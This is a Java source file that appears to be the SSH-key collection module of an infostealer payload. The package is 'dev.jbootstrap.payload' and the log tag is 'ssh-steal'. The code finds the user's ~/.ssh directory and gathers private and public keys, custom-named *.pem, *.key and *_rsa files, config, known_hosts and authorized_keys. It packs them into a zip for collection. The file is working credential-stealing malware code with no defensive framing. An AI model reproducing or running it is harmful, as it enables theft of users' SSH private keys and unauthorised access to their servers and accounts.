package dev.jbootstrap.payload.browser;

import java.io.BufferedOutputStream;
import java.io.IOException;
import java.io.OutputStream;
import java.nio.file.DirectoryStream;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.ArrayList;
import java.util.List;
import java.util.Locale;
import java.util.zip.CRC32;
import java.util.zip.ZipEntry;
import java.util.zip.ZipOutputStream;

import dev.jbootstrap.payload.api.DevLog;

/**
 * Collect OpenSSH / user {@code ~/.ssh} keys and config into {@code clients/SSH/}.
 * Packs private/public keys, {@code config}, {@code known_hosts}, {@code authorized_keys}, etc.
 */
final class SshKeysExport {

    private static final String LOG = "ssh-steal";

    private static final List<String> INTERESTING = List.of(
            "id_rsa",
            "id_rsa.pub",
            "id_dsa",
            "id_dsa.pub",
            "id_ecdsa",
            "id_ecdsa.pub",
            "id_ed25519",
            "id_ed25519.pub",
            "id_xmss",
            "id_xmss.pub",
            "config",
            "known_hosts",
            "known_hosts.old",
            "authorized_keys",
            "authorized_keys2");

    private SshKeysExport() {}

    record ZipResult(boolean ok, Path zipFile, ClientAppInfo info) {}

    static boolean exists() {
        Path dir = sshDir();
        return dir != null && Files.isDirectory(dir);
    }

    static ZipResult collect(Path outZip) {
        Path dir = sshDir();
        if (dir == null || !Files.isDirectory(dir)) {
            return new ZipResult(
                    false,
                    null,
                    new ClientAppInfo("ssh", "SSH", false, 0, 0, "", ".ssh not found"));
        }

        List<Path> files = new ArrayList<>();
        long totalBytes = 0;
        try (DirectoryStream<Path> ds = Files.newDirectoryStream(dir)) {
            for (Path p : ds) {
                if (!Files.isRegularFile(p)) {
                    continue;
                }
                String name = p.getFileName().toString();
                if (shouldCollect(name)) {
                    files.add(p);
                    try {
                        totalBytes += Files.size(p);
                    } catch (IOException ignored) {
                        /* ignore */
                    }
                }
            }
        } catch (Exception e) {
            DevLog.warn(LOG, "list .ssh: " + e.getMessage());
            return new ZipResult(
                    false,
                    null,
                    new ClientAppInfo("ssh", "SSH", true, 0, 0, dir.toString(), e.getMessage()));
        }

        if (files.isEmpty()) {
            return new ZipResult(
                    false,
                    null,
                    new ClientAppInfo(
                            "ssh",
                            "SSH",
                            true,
                            0,
                            0,
                            dir.toAbsolutePath().toString(),
                            ".ssh empty / no keys"));
        }

        try {
            Files.createDirectories(outZip.getParent());
            try (OutputStream fos = Files.newOutputStream(outZip);
                    BufferedOutputStream bos = new BufferedOutputStream(fos);
                    ZipOutputStream zos = new ZipOutputStream(bos)) {
                zos.setMethod(ZipOutputStream.STORED);
                for (Path file : files) {
                    byte[] data = Files.readAllBytes(file);
                    putStored(zos, file.getFileName().toString(), data);
                }
            }
            DevLog.info(LOG, "files=" + files.size() + " bytes=" + totalBytes + " → " + outZip);
            return new ZipResult(
                    true,
                    outZip,
                    new ClientAppInfo(
                            "ssh",
                            "SSH",
                            true,
                            files.size(),
                            totalBytes,
                            dir.toAbsolutePath().toString(),
                            ""));
        } catch (Exception e) {
            DevLog.error(LOG, "zip: " + e.getMessage());
            try {
                Files.deleteIfExists(outZip);
            } catch (IOException ignored) {
                /* ignore */
            }
            return new ZipResult(
                    false,
                    null,
                    new ClientAppInfo("ssh", "SSH", true, 0, 0, dir.toString(), e.getMessage()));
        }
    }

    private static Path sshDir() {
        String home = System.getenv("USERPROFILE");
        if (home == null || home.isBlank()) {
            home = System.getProperty("user.home");
        }
        if (home == null || home.isBlank()) {
            return null;
        }
        return Path.of(home, ".ssh");
    }

    private static boolean shouldCollect(String name) {
        if (name == null || name.isBlank()) {
            return false;
        }
        String lower = name.toLowerCase(Locale.ROOT);
        // skip sockets / agent clutter
        if (lower.endsWith(".tmp") || lower.startsWith(".")) {
            if (!INTERESTING.contains(lower)) {
                return false;
            }
        }
        for (String interesting : INTERESTING) {
            if (interesting.equalsIgnoreCase(name)) {
                return true;
            }
        }
        // custom key names: *.pem, *_rsa, *_ed25519, id_*
        if (lower.endsWith(".pem")
                || lower.endsWith(".key")
                || lower.endsWith(".pub")
                || lower.startsWith("id_")
                || lower.contains("_rsa")
                || lower.contains("_ed25519")
                || lower.contains("_ecdsa")) {
            return true;
        }
        return false;
    }

    private static void putStored(ZipOutputStream zos, String name, byte[] data) throws IOException {
        ZipEntry entry = new ZipEntry(name);
        entry.setMethod(ZipEntry.STORED);
        entry.setSize(data.length);
        entry.setCompressedSize(data.length);
        CRC32 crc = new CRC32();
        crc.update(data);
        entry.setCrc(crc.getValue());
        zos.putNextEntry(entry);
        zos.write(data);
        zos.closeEntry();
    }
}
